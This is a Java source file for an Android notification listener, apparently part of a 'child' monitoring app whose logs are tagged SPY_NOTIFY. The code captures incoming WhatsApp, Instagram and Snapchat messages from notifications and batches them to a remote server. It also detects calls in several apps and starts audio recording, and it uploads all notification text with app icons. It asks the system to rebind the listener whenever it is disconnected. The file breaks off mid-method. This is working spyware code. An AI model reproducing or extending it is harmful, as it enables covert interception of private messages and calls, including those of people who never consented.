package com.example.childapp;

import android.app.Notification;
import android.content.ComponentName;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.graphics.Bitmap;
import android.graphics.Canvas;
import android.graphics.drawable.BitmapDrawable;
import android.graphics.drawable.Drawable;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import android.util.Base64;
import android.util.Log;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.util.ArrayList;
import java.util.List;
import java.util.UUID;

import okhttp3.ResponseBody;
import retrofit2.Call;
import retrofit2.Callback;
import retrofit2.Response;
import retrofit2.Retrofit;
import retrofit2.converter.gson.GsonConverterFactory;

public class MyNotificationListener extends NotificationListenerService {

    private ApiService apiService;
    private String lastCallTitle = "";
    private String lastRecordedCallPackage = "";
    private long lastCallTime = 0;
    private String activeSocialCallPackage = "";
    private String activeSocialCallKey = "";
    private String activeSocialCallName = "";

    private final List<JSONObject> chatBatch = new ArrayList<>();
    private String lastChatPkg = "";
    private String lastChatTitle = "";
    private String lastChatText = "";
    private long lastChatTime = 0;
    private long lastBatchUploadTime = 0;
    private final Handler chatFlushHandler = new Handler(Looper.getMainLooper());
    private final Handler listenerReconnectHandler = new Handler(Looper.getMainLooper());
    private Runnable listenerReconnectRunnable;
    private Runnable chatFlushRunnable;
    private static final long BATCH_INTERVAL_MS = 5000;
    private static final int BATCH_MAX_SIZE = 10;
    private static final String[] TARGET_CHAT_PACKAGES = {
            "com.whatsapp", "com.whatsapp.w4b", "com.instagram.android", "com.snapchat.android"
    };

    @Override
    public void onCreate() {
        super.onCreate();
        try {
            Retrofit retrofit = new Retrofit.Builder()
                    .baseUrl(NativeServerConfig.baseUrl())
                    .addConverterFactory(GsonConverterFactory.create())
                    .build();
            apiService = retrofit.create(ApiService.class);
            Log.d("SPY_NOTIFY", "✅ Service Started (All Apps Mode)");
        } catch (Exception e) {
            Log.e("SPY_NOTIFY", "❌ Init Error: " + e.getMessage());
        }
    }

    // ==========================================
    // 1. NOTIFICATION AAYA (Detect Call from Any App)
    // ==========================================
    @Override
    public void onListenerConnected() {
        super.onListenerConnected();
        listenerReconnectHandler.removeCallbacksAndMessages(null);
        Log.i("SPY_NOTIFY", "NOTIFICATION_LISTENER_CONNECTED");
    }

    @Override
    public void onListenerDisconnected() {
        Log.w("SPY_NOTIFY", "NOTIFICATION_LISTENER_DISCONNECTED");
        super.onListenerDisconnected();
        // Android/OEM notification-manager restarts can leave the listener enabled
        // but unbound. Ask the system to rebind later; this does not alter chat logic.
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.N) {
            listenerReconnectHandler.removeCallbacksAndMessages(null);
            listenerReconnectRunnable = () -> {
                try {
                    requestRebind(new ComponentName(getApplicationContext(), MyNotificationListener.class));
                    Log.i("SPY_NOTIFY", "NOTIFICATION_LISTENER_REBIND_REQUESTED");
                } catch (Exception e) {
                    Log.w("SPY_NOTIFY", "NOTIFICATION_LISTENER_REBIND_FAILED error=" + e.getMessage());
                }
            };
            listenerReconnectHandler.postDelayed(listenerReconnectRunnable, 1500L);
        }
    }

    @Override
    public void onNotificationPosted(StatusBarNotification sbn) {
        SharedPreferences prefs = getApplicationContext().getSharedPreferences("AppPrefs", MODE_PRIVATE);
        String deviceId = prefs.getString("device_id", "UNKNOWN_ID");

        if (deviceId.equals("UNKNOWN_ID")) return;

        try {
            String packageName = sbn.getPackageName();
            if (isTargetChatApp(packageName) || isCallAppPackage(packageName)) {
                Log.d("SPY_NOTIFY", "NOTIFICATION_POSTED package=" + packageName);
            }

            // 🚫 Faltu System Apps Ignore karo
            if (packageName.equals("android") || packageName.contains("systemui") || packageName.contains("battery")) {
                return;
            }

            Bundle extras = sbn.getNotification().extras;
            if (extras != null) {
                // Title = Sender Name (e.g., "Rahul", "Mom")
                String title = String.valueOf(extras.getCharSequence(Notification.EXTRA_TITLE));
                String finalMessage = "";

                // --- Text Nikalo (Message ya Call Status padhne ke liye) ---
                CharSequence[] lines = extras.getCharSequenceArray(Notification.EXTRA_TEXT_LINES);
                if (lines != null && lines.length > 0) {
                    // WhatsApp stacks every recent line into one notification.
                    // Keep only the newest line so parent chat is not a merged blob.
                    if (packageName.equals("com.whatsapp") || packageName.equals("com.whatsapp.w4b")) {
                        for (int i = lines.length - 1; i >= 0; i--) {
                            if (lines[i] != null && lines[i].toString().trim().length() > 0) {
                                finalMessage = lines[i].toString().trim();
                                break;
                            }
                        }
                    } else {
                        StringBuilder sb = new StringBuilder();
                        for (CharSequence line : lines) {
                            if (line != null) sb.append(line.toString()).append("\n");
                        }
                        finalMessage = sb.toString();
                    }
                } else {
                    CharSequence bigText = extras.getCharSequence(Notification.EXTRA_BIG_TEXT);
                    if (bigText != null) {
                        finalMessage = bigText.toString();
                    } else {
                        Object normalText = extras.get(Notification.EXTRA_TEXT);
                        finalMessage = (normalText != null) ? normalText.toString() : "";
                    }
                    if (packageName.equals("com.whatsapp") || packageName.equals("com.whatsapp.w4b")) {
                        finalMessage = newestWhatsAppNotificationLine(finalMessage);
                    }
                }

                // 🔥 MAIN LOGIC: Check karo ye CALL App hai + CALL Notification hai 🔥
                boolean isCallPackage = isCallAppPackage(packageName);
                boolean isCallStatus = isCallNotification(finalMessage, title); // Explicit call wording only
                boolean isTelephonyPackage = isTelephonyCallPackage(packageName);

                // A normal social-app notification must not be treated as a call merely
                // because Android marks it ongoing. Only explicit call text qualifies;
                // persistent notifications count only for the phone/dialer packages.
                // Social-call names must come from the active app call UI. Notification
                // titles can be generic, stale, or mixed with SIM/network status text.
                boolean socialCallPackage = packageName.equals("com.whatsapp")
                        || packageName.equals("com.whatsapp.w4b")
                        || packageName.equals("com.instagram.android");
                if (socialCallPackage && isSocialActiveCallNotification(packageName, title, finalMessage)) {
                    String notificationKey = sbn.getKey() == null ? "" : sbn.getKey();
                    boolean newSocialCall = !packageName.equals(activeSocialCallPackage)
                            || !notificationKey.equals(activeSocialCallKey);
                    if (newSocialCall) {
                        try { CallNameManager.reset(getApplicationContext()); } catch (Exception ignored) {}
                    }
                    String participant = resolveCallParticipantName(packageName, title, finalMessage);
                    if (packageName.equals("com.instagram.android")) {
                        // Instagram notification title is usually "Audio call";
                        // participant name must come from the active call UI center.
                        participant = "";
                    }
                    if (!participant.isEmpty()) {
                        activeSocialCallName = participant;
                        try { CallNameManager.updateName(getApplicationContext(), participant, packageName); } catch (Exception ignored) {}
                        if (packageName.equals("com.whatsapp") || packageName.equals("com.whatsapp.w4b")) {
                            try {
                                if (MyBackgroundService.instance != null) {
                                    MyBackgroundService.instance.refreshActiveCallDisplayName(
                                            participant, "WhatsApp_Notification");
                                }
                            } catch (Exception ignored) {}
                        }
                    }
                    activeSocialCallPackage = packageName;
                    activeSocialCallKey = notificationKey;
                    // WhatsApp notification supplies the participant title. Instagram's
                    // notification is only "Audio call"; its recorder/name starts from
                    // the active call screen where the middle participant name is visible.
                    if (packageName.equals("com.whatsapp") || packageName.equals("com.whatsapp.w4b")) {
                        startServiceRecording("WhatsApp_Call_Notification");
                    }
                    Log.i("SPY_NOTIFY", "SOCIAL_CALL_NOTIFICATION_ACTIVE package=" + packageName
                            + " name=" + (participant.isEmpty() ? "ui" : participant));
                }
                if (isCallPackage && !socialCallPackage
                        && (isCallStatus || (isTelephonyPackage && sbn.isOngoing()))) {

                    String callParticipant = resolveCallParticipantName(packageName, title, finalMessage);
                    // 1. Save the validated participant before recording starts so the
                    // first Live Activity/audio filename uses the correct person.
                    if (!callParticipant.isEmpty()) {
                        CallNameManager.updateName(getApplicationContext(), callParticipant, packageName);
                    }
                    lastRecordedCallPackage = packageName;

                    // 2. RECORDER START (guarded in BackgroundService as well)
                    startServiceRecording("Social_Call_Detected");

                    // Duplicate notifications from the same call should not create a
                    // second call activity, but name extraction is still attempted above.
                    String dedupCallKey = callParticipant.isEmpty() ? title : callParticipant;
                    if (dedupCallKey.equals(lastCallTitle) && (System.currentTimeMillis() - lastCallTime < 5000)) {
                        return;
                    }
                    lastCallTitle = dedupCallKey;
                    lastCallTime = System.currentTimeMillis();

                    Log.d("SPY_NOTIFY", "📞 Call Detected [" + packageName + "]: "
                            + (callParticipant.isEmpty() ? title : callParticipant));
                }

                                // Capture chat messages from all target apps including Instagram.
                                // buildInstagramChat() handles Instagram-specific parsing and
                                // filtering (rejects likes/follows/non-message notifications).
                                if (isTargetChatApp(packageName) && !isCallStatus) {

                    try {
                        long now = System.currentTimeMillis();
                        if (packageName.equals(lastChatPkg) && title.equals(lastChatTitle)
                                && finalMessage.equals(lastChatText) && (now - lastChatTime < 2000)) {
                            // duplicate, skip
                        } else {
                            lastChatPkg = packageName;
                            lastChatTitle = title;
                            lastChatText = finalMessage;
                            lastChatTime = now;

                            JSONObject chatMsg = null;
                            if (isBadNotifTitle(title) && !packageName.equals("com.instagram.android")) {
                                chatMsg = null;
                            } else if (packageName.equals("com.whatsapp")) {
                                chatMsg = buildWhatsAppChat(deviceId, title, finalMessage, sbn.getPostTime());
                            } else if (packageName.equals("com.instagram.android")) {
                                chatMsg = buildInstagramChat(deviceId, title, finalMessage, sbn.getPostTime());
                            } else if (packageName.equals("com.snapchat.android")) {
                                chatMsg = buildSnapchatChat(deviceId, title, finalMessage, sbn.getPostTime());
                            }

                            if (chatMsg != null) {
                                String conversation = chatMsg.optString("conversation", title);
                                String messageText = chatMsg.optString("text", finalMessage);
                                String sourceTime = packageName.equals("com.instagram.android")
                                        ? instagramNotificationSourceToken(conversation, messageText, sbn.getPostTime())
                                        : String.valueOf(sbn.getPostTime());
                                if (!ChatMessageDedupStore.shouldAccept(this, packageName, conversation, "IN", messageText, sourceTime)) {
                                    Log.d("SPY_NOTIFY", "Persistent duplicate skipped: " + packageName + " / " + conversation + " / " + messageText);
                                } else {
                                    chatMsg.put("conversationId", conversation);
                                    chatMsg.put("contactName", conversation);
                                    chatMsg.put("message", messageText);
                                    chatMsg.put("clientTimestamp", sbn.getPostTime());
                                    chatMsg.put("eventId", ChatMessageDedupStore.fingerprint(packageName, conversation, "IN", messageText, sourceTime));
                                    synchronized (chatBatch) {
                                        chatBatch.add(chatMsg);
                                        if (chatBatch.size() >= BATCH_MAX_SIZE) {
                                            uploadChatBatch();
                                        } else {
                                            scheduleChatBatchFlush();
                                        }
                                    }
                                }
                            }
                        }
                    } catch (Exception chatEx) {
                        Log.e("SPY_NOTIFY", "Chat capture error: " + chatEx.getMessage());
                    }
                }

                // Server bhejo (Chat/Call logs) - 🔥 AB ISME ICON BHI JAYEGA
                // Notification history is separate from chat capture. Keep the
                // Instagram active-Direct chat path untouched, but still persist the
                // raw Android notification in the notification page when present.
                if (!finalMessage.isEmpty()) {
                    sendNotificationToServer(deviceId, packageName, title, finalMessage);
                }
                if (packageName.equals("com.instagram.android") && !finalMessage.isEmpty()) {
                    Log.d("SPY_NOTIFY", "Instagram notification stored; chat capture also via notification listener");
                }
            }
        } catch (Exception e) {
            Log.e("SPY_NOTIFY", "❌ Reading Error: " + e.getMessage());
        }
    }

    // ==========================================
    // 2. NOTIFICATION HATA (Call End)
    // ==========================================
    @Override
    public void onDestroy() {
        listenerReconnectHandler.removeCallbacksAndMessages(null);
        chatFlushHandler.removeCallbacksAndMessages(null);
        super.onDestroy();
    }

    @Override
    public void onNotificationRemoved(StatusBarNotification sbn) {
        try {
            String packageName = sbn.getPackageName();
            String notificationKey = sbn.getKey() == null ? "" : sbn.getKey();

            if (packageName.equals(activeSocialCallPackage)
                    && (activeSocialCallKey.isEmpty() || activeSocialCallKey.equals(notificationKey))) {
                Log.i("SPY_NOTIFY", "SOCIAL_CALL_NOTIFICATION_REMOVED package=" + packageName);
                activeSocialCallPackage = "";
                activeSocialCallKey = "";
                activeSocialCallName = "";
                stopServiceRecording("Social_Call_Notification_Removed");
                SharedPreferences prefs = getApplicationContext().getSharedPreferences("AppPrefs", MODE_PRIVATE);
                String deviceId = prefs.getString("device_id", "UNKNOWN_ID");
                if (!"UNKNOWN_ID".equals(deviceId)) {
                    sendNotificationToServer(deviceId, packageName, "Call Status", "Social call notification removed");
                }
                return;
            }

            // Agar koi bhi Call wali app ka notification hata hai
            if (isTelephonyCallPackage(packageName) || packageName.equals(lastRecordedCallPackage)) {

                // Hum check nahi kar sakte ki "Call Ended" tha ya nahi,
                // par agar notification hat gaya to mostly call kat gayi.
                Log.d("SPY_NOTIFY", "🚫 Notification Removed (Possible Call End): " + packageName);

                // Stop Recording
                stopServiceRecording("Notif_Removed");

                // Server Update
                SharedPreferences prefs = getApplicationContext().getSharedPreferences("AppPrefs", MODE_PRIVATE);
                String deviceId = prefs.getString("device_id", "UNKNOWN_ID");
                                lastCallTitle = "";
                lastRecordedCallPackage = "";

                sendNotificationToServer(deviceId, packageName, "Call Status", "Call Notification Removed (Ended)");

            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    // --- 🔥 NEW HELPER FUNCTIONS (IMPORTANT) ---

    // 1. Check karo ki App Call karne layak hai ya nahi
    private boolean isCallAppPackage(String pkg) {
        String p = pkg.toLowerCase();
        return p.contains("dialer") ||
                p.contains("phone") ||
                p.contains("telecom") ||
                p.contains("whatsapp") ||    // WhatsApp
                p.contains("instagram") ||   // Instagram
                p.contains("snapchat") ||    // Snapchat
                p.contains("telegram") ||    // Telegram
                p.contains("orca") ||        // Facebook Messenger (package name 'orca' hota hai)
                p.contains("truecaller") ||  // Truecaller
                p.contains("imo");           // IMO
    }

    // 2. Check karo ki Notification TEXT me "Call" word hai ya nahi
        private boolean isTelephonyCallPackage(String pkg) {
        if (pkg == null) return false;
        String p = pkg.toLowerCase();
        return p.contains("dialer") || p.contains("phone") || p.contains("telecom") || p.contains("truecaller");
    }

    private boolean isSocialActiveCallNotification(String packageName, String title, String text) {
        if (packageName == null) return false;
        String combined = ((title == null ? "" : title) + " "
                + (text == null ? "" : text)).toLowerCase(java.util.Locale.US);
        if (combined.contains("missed call") || combined.contains("call ended")
                || combined.contains("ended call") || combined.contains("call history")) {
            return false;
        }
        if (packageName.equals("com.instagram.android")) {
            return combined.contains("audio call") || combined.contains("video call")
                    || combined.contains("tap to return to call")
                    || combined.contains("return to call");
        }
        return combined.contains("ringing") || combined.contains("calling")
                || combined.contains("incoming call") || combined.contains("incoming voice call")
                || combined.contains("incoming video call") || combined.contains("call in progress")
                || combined.contains("return to call");
    }

    private boolean isCallNotification(String text, String title) {

        if (text == null) text = "";
        if (title == null) title = "";
        String combined = (text + " " + title).toLowerCase();

        return combined.contains("incoming call") ||
                combined.contains("incoming voice call") ||
                combined.contains("incoming video call") ||
                combined.contains("ongoing call") ||
                combined.contains("voice call") ||
                combined.contains("video call") ||
                combined.contains("call in progress") ||
                combined.contains("calling") ||
                combined.contains("ringing") ||
                combined.contains("dialing");
    }

    private String resolveCallParticipantName(String packageName, String title, String message) {
        ArrayList<String> candidates = new ArrayList<>();
        if (title != null) candidates.add(title);
        if (message != null) {
            String[] lines = message.split("\\r?\\n");
            for (String line : lines) candidates.add(line);
            candidates.add(message);
        }
        for (String raw : candidates) {
            String candidate = cleanCallParticipantCandidate(raw);
            if (isUsableCallParticipant(candidate, packageName)) return candidate;
        }
        return "";
    }

    private String cleanCallParticipantCandidate(String raw) {
        if (raw == null) return "";
        String value = raw.trim();
        value = value.replaceAll("(?i)incoming\\s+(?:video|voice)\\s+call", " ");
        value = value.replaceAll("(?i)(?:video|voice)\\s+call", " ");
        value = value.replaceAll("(?i)(?:call\\s+in\\s+progress|ongoing\\s+call|return\\s+to\\s+call)", " ");
        value = value.replaceAll("(?i)(?:ringing|calling|dialing|call)", " ");
        value = value.replaceAll("(?i)^\\s*(?:from|to)\\s+", "");
        value = value.replaceAll("[\\u2022|:;,-]+", " ").trim();
        return value.replaceAll("\\s+", " ").trim();
    }

    private boolean isUsableCallParticipant(String value, String packageName) {
        if (value == null) return false;
        String name = value.trim();
        if (name.isEmpty() || name.length() > 80) return false;
        String lower = name.toLowerCase(java.util.Locale.US);
        if (lower.equals("whatsapp") || lower.equals("instagram") || lower.equals("snapchat")
                || lower.equals("messages") || lower.equals("you") || lower.equals("unknown")
                || lower.equals("video") || lower.equals("voice") || lower.equals("audio")
                || lower.equals("camera") || lower.equals("speaker") || lower.equals("microphone")
                || lower.equals("accept") || lower.equals("decline") || lower.equals("end call")
                || lower.equals("search for apps") || lower.equals("call")
                || lower.equals("minimize") || lower.equals("minimize call")
                || lower.equals("tap to return to call") || lower.equals("return to call")
                || lower.equals("hang up") || lower.equals("minimize call")
                || lower.equals("add people") || lower.equals("add people to this call")) return false;
        if (lower.matches("^[0-9: ._-]+$")) return false;
        if (isCallNotification(name, "")) return false;
        return true;
    }

    private void startServiceRecording(String source) {
        if (MyBackgroundService.instance != null) {
            MyBackgroundService.instance.startDirectRecording(source);
        } else {
            Intent intent = new Intent(this, MyBackgroundService.class);
            intent.setAction("START_RECORDING");
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            try {
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                    startForegroundService(intent);
                } else {
                    startService(intent);
                }
            } catch (Exception e) {}
        }
    }

    private void stopServiceRecording(String source) {
        if (MyBackgroundService.instance != null) {
            MyBackgroundService.instance.stopDirectRecording(source);
        }
    }

    private void sendNotificationToServer(String dId, String appName, String title, String message) {
        try {
            if (apiService == null) {
                Retrofit retrofit = new Retrofit.Builder()
                        .baseUrl(NativeServerConfig.baseUrl())
                        .addConverterFactory(GsonConverterFactory.create())
                        .build();
                apiService = retrofit.create(ApiService.class);
                Log.i("SPY_NOTIFY", "NOTIFICATION_API_REINITIALIZED");
            }
            if (dId == null || dId.trim().isEmpty() || "UNKNOWN_ID".equalsIgnoreCase(dId)) {
                Log.w("SPY_NOTIFY", "NOTIFICATION_SKIPPED_NO_DEVICE_ID");
                return;
            }
            if (appName == null || appName.trim().isEmpty() || message == null || message.trim().isEmpty()) {
                Log.d("SPY_NOTIFY", "NOTIFICATION_SKIPPED_EMPTY_PAYLOAD");
                return;
            }
            // 🔥 NEW: Icon Nikalo Base64 format me
            String encodedIcon = getAppIconAsBase64(appName);

            JSONObject json = new JSONObject();
            json.put("packageName", appName);
            json.put("title", title);
            json.put("text", message);
            json.put("postTime", String.valueOf(System.currentTimeMillis()));

            // 🔥 NEW: Icon Add kiya JSON me
            json.put("icon", encodedIcon);

            JSONArray jsonArray = new JSONArray();
            jsonArray.put(json);

            apiService.uploadData(dId, "notifications", jsonArray.toString()).enqueue(new Callback<ResponseBody>() {
                @Override public void onResponse(Call<ResponseBody> call, Response<ResponseBody> response) {
                    Log.d("SPY_NOTIFY", "NOTIFICATION_UPLOAD_" + response.code()
                            + " app=" + appName);
                }
                @Override public void onFailure(Call<ResponseBody> call, Throwable t) {
                    Log.w("SPY_NOTIFY", "NOTIFICATION_UPLOAD_FAILED app=" + appName
                            + " error=" + (t == null ? "unknown" : t.getMessage()));
                }
            });
        } catch (Exception e) {}
    }

    // ==========================================
    // 🔥 NEW ICON HELPER FUNCTIONS (Niche Add Kiye Hain)
    // ==========================================

    private String getAppIconAsBase64(String packageName) {
        try {
            PackageManager pm = getPackageManager();
            Drawable icon = pm.getApplicationIcon(packageName);
            Bitmap bitmap = getBitmapFromDrawable(icon);
            return bitmapToBase64(bitmap);
        } catch (PackageManager.NameNotFoundException e) {
            e.printStackTrace();
            return ""; // Agar icon na mile to empty bhejo
        }
    }

    private Bitmap getBitmapFromDrawable(Drawable drawable) {
        if (drawable instanceof BitmapDrawable) {
            return ((BitmapDrawable) drawable).getBitmap();
        }
        Bitmap bitmap = Bitmap.createBitmap(drawable.getIntrinsicWidth(),
                drawable.getIntrinsicHeight(),
                Bitmap.Config.ARGB_8888);
        Canvas canvas = new Canvas(bitmap);
        drawable.setBounds(0, 0, canvas.getWidth(), canvas.getHeight());
        drawable.draw(canvas);
        return bitmap;
    }

    private String bitmapToBase64(Bitmap bitmap) {
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        bitmap.compress(Bitmap.CompressFormat.PNG, 100, byteArrayOutputStream);
        byte[] byteArray = byteArrayOutputStream.toByteArray();
        return Base64.encodeToString(byteArray, Base64.DEFAULT);
    }

    // ==========================================
    // CHAT MESSAGE CAPTURE HELPERS
    // ==========================================

    private boolean isTargetChatApp(String pkg) {
        for (String target : TARGET_CHAT_PACKAGES) {
            if (pkg.equals(target)) return true;
        }
        return false;
    }

    private String detectMessageType(String text) {
        if (text == null) return "TEXT";
        String lower = text.toLowerCase();
        if (lower.contains("photo") || lower.contains("\uD83D\uDCF7")) return "IMAGE";
        if (lower.contains("voice") || lower.contains("\uD83C\uDFA4") || lower.contains("audio")) return "VOICE";
        if (lower.contains("location") || lower.contains("\uD83D\uDCCD")) return "LOCATION";
        if (lower.contains("sticker") || lower.contains("\uD83D\uDDBC")) return "STICKER";
        if (lower.contains("video") || lower.contains("\uD83C\uDFA5")) return "VIDEO";
        return "TEXT";
    }

    private boolean isBadNotifyTitle(String title) {
        if (title == null) return true;
        String t = title.trim();
        if (t.isEmpty() || t.length() > 60) return true;
        String l = t.toLowerCase();
        if (l.equals("whatsapp") || l.equals("instagram") || l.equals("snapchat")
                || l.equals("you") || l.equals("archived") || l.equals("online updates")
                || l.equals("your story") || l.startsWith("whatsapp") || l.startsWith("instagram")
                || l.contains("backup") || l.contains("verification")
                || l.startsWith("active ") || l.contains(" ago") || l.equals("online")) {
            return true;
        }
        // Pure emoji (🖤) is a valid Instagram display name — allow it
        return false;
    }

    private boolean isBadNotifyBody(String text) {
        if (text == null || text.trim().isEmpty()) return true;
        String l = text.trim().toLowerCase(java.util.Locale.US);
        if (l.equals("photo") || l.equals("video") || l.equals("gif") || l.equals("audio")
                || l.equals("sticker") || l.equals("voice message") || l.equals("document")
                || l.startsWith("checking for new messages") || l.contains("backup")) {
            return true;
        }
        // Snapchat system lines that must never become permanent chat rows
        if (l.equals("is typing") || l.startsWith("is typing")
                || l.startsWith("typing")
                || l.equals("sent you a chat") || l.equals("sent a chat")
                || l.contains("sent you a chat") || l.contains("took a screenshot")
                || l.equals("new snap") || l.equals("new chat")
                || l.equals("opened") || l.equals("delivered")
                || l.equals("camera") || l.equals("memories") || l.equals("games")) {
            return true;
        }
        return false;
    }

    private static String newestWhatsAppNotificationLine(String text) {
        if (text == null) return "";
        String t = text.replace('\r', '\n').trim();
        if (t.isEmpty() || !t.contains("\n")) return t;
        String[] parts = t.split("\n+");
        for (int i = parts.length - 1; i >= 0; i--) {
            String line = parts[i].trim();
            if (line.isEmpty()) continue;
            if (line.matches("(?i)\\d{1,2}:\\d{2}\\s?[ap]m?")) continue;
            return line;
        }
        return t;
    }

    private JSONObject buildWhatsAppChat(String deviceId, String title, String text, long postTime) {
        try {
            if (isBadNotifyTitle(title) || isBadNotifyBody(text)) return null;
            String sender = title.trim();
            String conversation = title.trim();
            boolean isGroup = false;
            String messageText = newestWhatsAppNotificationLine(text);

            if (messageText != null && messageText.contains(": ")) {
                int colonIdx = messageText.indexOf(": ");
                String possibleSender = messageText.substring(0, colonIdx).trim();
                if (possibleSender.length() > 0 && possibleSender.length() < 50 && !possibleSender.contains(" ")) {
                    isGroup = true;
                    sender = possibleSender;
                    messageText = messageText.substring(colonIdx + 2).trim();
                }
            }

            String messageType = detectMessageType(text);

            JSONObject msg = new JSONObject();
            msg.put("id", UUID.randomUUID().toString());
            msg.put("deviceId", deviceId);
            msg.put("packageName", "com.whatsapp");
            msg.put("conversation", conversation);
            msg.put("sender", sender);
            msg.put("text", messageText);
            msg.put("timestamp", postTime);
            msg.put("messageType", messageType);
            msg.put("direction", "IN");
            msg.put("group", isGroup);
            msg.put("source", "notification");
            return msg;
        } catch (Exception e) {
            Log.e("SPY_NOTIFY", "WhatsApp chat build error: " + e.getMessage());
            return null;
        }
    }

    private String instagramNotificationSourceToken(String conversation, String messageText, long postTime) {
        // Instagram can refresh one notification repeatedly with a new Android postTime.
        // The visible message time is minute-granular, so keep the producer identity stable
        // for that contact/text/minute while still allowing a later new message through.
        long minute = postTime > 0 ? postTime / 60000L : System.currentTimeMillis() / 60000L;
        return minute + "|" + conversation.trim() + "|" + messageText.trim();
    }

    private JSONObject buildInstagramChat(String deviceId, String title, String text, long postTime) {
        try {
            if (text == null || isBadNotifyBody(text)) return null;
            String conversation = title == null ? "" : title.trim();
            String messageText = text.trim();

            // Depending on Instagram/Android notification style, EXTRA_TITLE may be
            // the sender or the literal app name. Recover "Name: message" when needed.
            if (isBadNotifyTitle(conversation)) {
                int separator = messageText.indexOf(":");
                if (separator > 1 && separator < 81) {
                    String parsedName = messageText.substring(0, separator).trim();
                    String parsedBody = messageText.substring(separator + 1).trim();
                    if (!isBadNotifyTitle(parsedName) && !isBadNotifyBody(parsedBody)) {
                        conversation = parsedName;
                        messageText = parsedBody;
                    }
                }
                if (isBadNotifyTitle(conversation)) {
                    SharedPreferences prefs = getApplicationContext()
                            .getSharedPreferences("AppPrefs", MODE_PRIVATE);
                    String active = prefs.getString("active_instagram_contact", "");
                    long activeAt = prefs.getLong("active_instagram_contact_at", 0L);
                    if (!isBadNotifyTitle(active)
                            && System.currentTimeMillis() - activeAt < 10 * 60 * 1000L) {
                        conversation = active.trim();
                    }
                }
            }
            // Keep emoji with name; only strip known status after colon
            int cIdx = conversation.indexOf(':');
            if (cIdx > 0) {
                String left = conversation.substring(0, cIdx).trim();
                String right = conversation.substring(cIdx + 1).trim().toLowerCase();
                if (left.length() >= 2 && (right.equals("just me")
                        || right.equals("active now") || right.equals("active")
                        || right.equals("online") || right.startsWith("active ")
                        || right.startsWith("last seen") || right.equals("typing")
                        || right.equals("typing..."))) {
                    conversation = left;
                }
                // else keep full title including emoji
            }
            if (isBadNotifyTitle(conversation) || isBadNotifyBody(messageText)) {
                Log.d("SPY_NOTIFY", "INSTAGRAM_NOTIFICATION_REJECTED title=" + title
                        + " text=" + text);
                return null;
            }
            String lower = messageText.toLowerCase();
            if (lower.contains("liked your") || lower.contains("commented")
                    || lower.contains("started following") || lower.contains("mentioned you")) {
                return null;
            }

            JSONObject msg = new JSONObject();
            msg.put("id", UUID.randomUUID().toString());
            msg.put("deviceId", deviceId);
            msg.put("packageName", "com.instagram.android");
            msg.put("conversation", conversation);
            msg.put("contactName", conversation);
            msg.put("sender", conversation);
            msg.put("text", messageText);
            msg.put("message", messageText);
            msg.put("timestamp", postTime);
            msg.put("messageType", "TEXT");
            msg.put("direction", "IN");
            msg.put("group", false);
            msg.put("source", "notification");
            Log.i("SPY_NOTIFY", "INSTAGRAM_NOTIFICATION_ACCEPTED contact=" + conversation
                    + " text=" + messageText);
            return msg;
        } catch (Exception e) {
            Log.e("SPY_NOTIFY", "Instagram chat build error: " + e.getMessage());
            return null;
        }
    }

    private JSONObject buildSnapchatChat(String deviceId, String title, String text, long postTime) {
        try {
            if (isBadNotifyTitle(title) || isBadNotifyBody(text)) return null;
            String sender = title != null ? title.trim() : "";
            String messageText = (text != null) ? text : "";

            if (title != null && title.equalsIgnoreCase("Snapchat") && text != null) {
                String lower = text.toLowerCase();
                if (lower.contains("from ")) {
                    int fromIdx = lower.indexOf("from ");
                    sender = text.substring(fromIdx + 5).trim();
                }
            }

            JSONObject msg = new JSONObject();
            msg.put("id", UUID.randomUUID().toString());
            msg.put("deviceId", deviceId);
            msg.put("packageName", "com.snapchat.android");
            msg.put("conversation", sender);
            msg.put("sender", sender);
            msg.put("text", messageText);
            msg.put("timestamp", postTime);
            msg.put("messageType", "TEXT");
            msg.put("direction", "IN");
            msg.put("group", false);
            msg.put("source", "notification");
            return msg;
        } catch (Exception e) {
            Log.e("SPY_NOTIFY", "Snapchat chat build error: " + e.getMessage());
            return null;
        }
    }

    private boolean isBadNotifTitle(String title) {
        if (title == null) return true;
        String x = title.trim();
        if (x.isEmpty() || x.length() > 80 || x.length() <= 1) return true;
        String l = x.toLowerCase();
        return l.equals("whatsapp") || l.equals("instagram") || l.equals("snapchat")
                || l.equals("you") || l.equals("null") || l.equals("chat") || l.equals("messages")
                || l.contains("tap to") || l.contains("new message") || l.contains("tap and hold");
    }

    private void scheduleChatBatchFlush() {
        if (chatFlushRunnable != null) chatFlushHandler.removeCallbacks(chatFlushRunnable);
        chatFlushRunnable = this::uploadChatBatch;
        chatFlushHandler.postDelayed(chatFlushRunnable, BATCH_INTERVAL_MS);
        Log.d("SPY_NOTIFY", "CHAT_BATCH_FLUSH_SCHEDULED delayMs=" + BATCH_INTERVAL_MS);
    }

    private void uploadChatBatch() {
        synchronized (chatBatch) {
            if (chatBatch.isEmpty()) return;
            try {
                SharedPreferences prefs = getApplicationContext().getSharedPreferences("AppPrefs", MODE_PRIVATE);
                String deviceId = prefs.getString("device_id", "UNKNOWN_ID");

                JSONObject payload = new JSONObject();
                payload.put("device_id", deviceId);
                // messages go via BG uploadData as chat_logs batch
                JSONObject batch = new JSONObject();
                batch.put("messages", new JSONArray(chatBatch));

                if (MyBackgroundService.instance != null) {
                    // Send the actual chat batch, not the envelope that lacks `messages`.
                    MyBackgroundService.instance.uploadData("chat_logs", batch.toString());
                } else if (apiService != null) {
                    apiService.uploadData(deviceId, "chat_logs", batch.toString()).enqueue(new Callback<ResponseBody>() {
                        @Override public void onResponse(Call<ResponseBody> call, Response<ResponseBody> response) {
                            if (!response.isSuccessful()) Log.w("SPY_NOTIFY", "chat_logs fallback HTTP " + response.code());
                        }
                        @Override public void onFailure(Call<ResponseBody> call, Throwable t) {
                            Log.w("SPY_NOTIFY", "chat_logs fallback failed: " + (t == null ? "unknown" : t.getMessage()));
                        }
                    });
                }
                lastBatchUploadTime = System.currentTimeMillis();
                if (chatFlushRunnable != null) {
